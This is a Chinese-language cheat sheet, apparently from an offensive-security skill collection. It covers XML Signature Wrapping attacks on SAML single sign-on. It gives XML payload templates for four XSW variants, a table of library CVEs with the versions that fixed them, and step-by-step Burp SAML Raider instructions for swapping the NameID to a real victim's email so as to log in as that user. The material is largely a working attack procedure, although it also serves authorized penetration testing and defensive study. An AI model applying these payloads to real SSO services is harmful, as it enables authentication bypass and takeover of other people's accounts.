# XSW 四变种完整 XML

本文件是 [saml SKILL.md](../SKILL.md) 的 XML 签名包装变种速查。重放/RelayState 见 [replay-and-relay.md](replay-and-relay.md)。

## 通用准备

1. 自助合法 SSO 登录，抓 SAMLResponse（base64 XML），解 base64。
2. Burp 装 **SAML Raider**（推荐）/ SAMLExtractor。
3. 改 `NameID` 为 `victim@example.com`。
4. 选不同 XSW 变种，SAML Raider 自动构造，重发到 SP ACS。
5. 看是否以 victim 身份登录成功。

## XSW1：复制 Assertion 在 Response

```xml
<samlp:Response ...>
  <saml:Assertion ID="_original">
    <saml:Subject><saml:NameID>attacker@x.com</saml:NameID></saml:Subject>
    <ds:Signature>...签名覆盖原 Assertion（用合法 IdP 私钥，验签通过）...</ds:Signature>
  </saml:Assertion>
  <saml:Assertion ID="_evil">              <!-- 攻击者注入 -->
    <saml:Subject><saml:NameID>victim@x.com</saml:NameID></saml:Subject>
    <!-- 无签名 -->
  </saml:Assertion>
</samlp:Response>
```
验签器：验 `_original` 上签名 → 通过。  消费器：取第一个/最后一个 → 中 `_evil`。

## XSW2：Signature 移出 Assertion

```xml
<samlp:Response ...>
  <saml:Assertion ID="_original">
    <saml:Subject><saml:NameID>victim@x.com</saml:NameID></saml:Subject>
  </saml:Assertion>
  <ds:Signature>
    <ds:SignedInfo>
      <ds:Reference URI="#_original"/>     <!-- 仍引原 Assertion，验签通过 -->
    </ds:SignedInfo>
  </ds:Signature>
</samlp:Response>
```

## XSW3：外层包装

```xml
<samlp:Response ...>
  <saml:Assertion ID="_evil">              <!-- 外层 -->
    <saml:Subject><saml:NameID>victim@x.com</saml:NameID></saml:Subject>
    <saml:Assertion ID="_original">
      <ds:Signature>...原签名...</ds:Signature>
    </saml:Assertion>
  </saml:Assertion>
</samlp:Response>
```
消费器（某些库 XPath `//Assertion[1]`）取外层 `_evil`。

## XSW4：Signature 在 Assertion 内（变形）

```xml
<samlp:Response ...>
  <saml:Assertion ID="_evil">
    <saml:Subject><saml:NameID>victim@x.com</saml:NameID></saml:Subject>
    <ds:Signature>
      <ds:Reference URI="#_original"/>     <!-- 引不存在的原，松验签库误过 -->
    </ds:Signature>
  </saml:Assertion>
</samlp:Response>
```

## 各库历史 CVE 参考

| 库 | CVE | 修版本 |
|---|---|---|
| xmltooling (Shibboleth) | CVE-2018-0489 | 1.5.6+ |
| OpenSAML C++ | CVE-2018-0489 | 2.6.1+ |
| OneLogin php-saml | CVE-2017-11427 | 2.10+ |
| python3-saml | CVE-2017-11430 | 1.4.0+ |
| ruby ruby-saml | CVE-2017-11428 | 1.0.0+ |
| Node passport-saml | 多 XSW | 看版本 |

库版本低于修版本 → 高概率 XSW 可中。

## SAML Raider 操作步骤

1. Burp → Proxy → Intercept on。
2. 登录目标 SSO，截 SAML POST。
3. 右键 → Send to Repeater。
4. 右键 → SAML Raider → "SAML Message"。
5. 改 NameID 为 victim 邮箱。
6. "XSW Signature" 选 Variant 1/2/3/4。
7. Send，看响应 Set-Cookie 是否登录为 victim。

## 实测判定

- 登录后页面/接口返回 victim 信息 → 中。
- 仍登录 attacker → 该变种不可中，换下一变种。
- 报签名错误 → 验签严格，XSW 不可行，转重放/RelayState/未签名测试。

## 注意

- **逐变种测**——不同 SP 库对 XSW1-4 抗性不同，全测一遍。
- **保留原签名**——XSW 的精髓是验签器仍能验原签名通过，改的是消费对象。
- **NameID 命中真实用户**——改成不存在的用户不会登录成功，先用真实 victim 邮箱。
- **签名覆盖整 Response 的 SP 抗 XSW 强**——转打注释注入或重放。
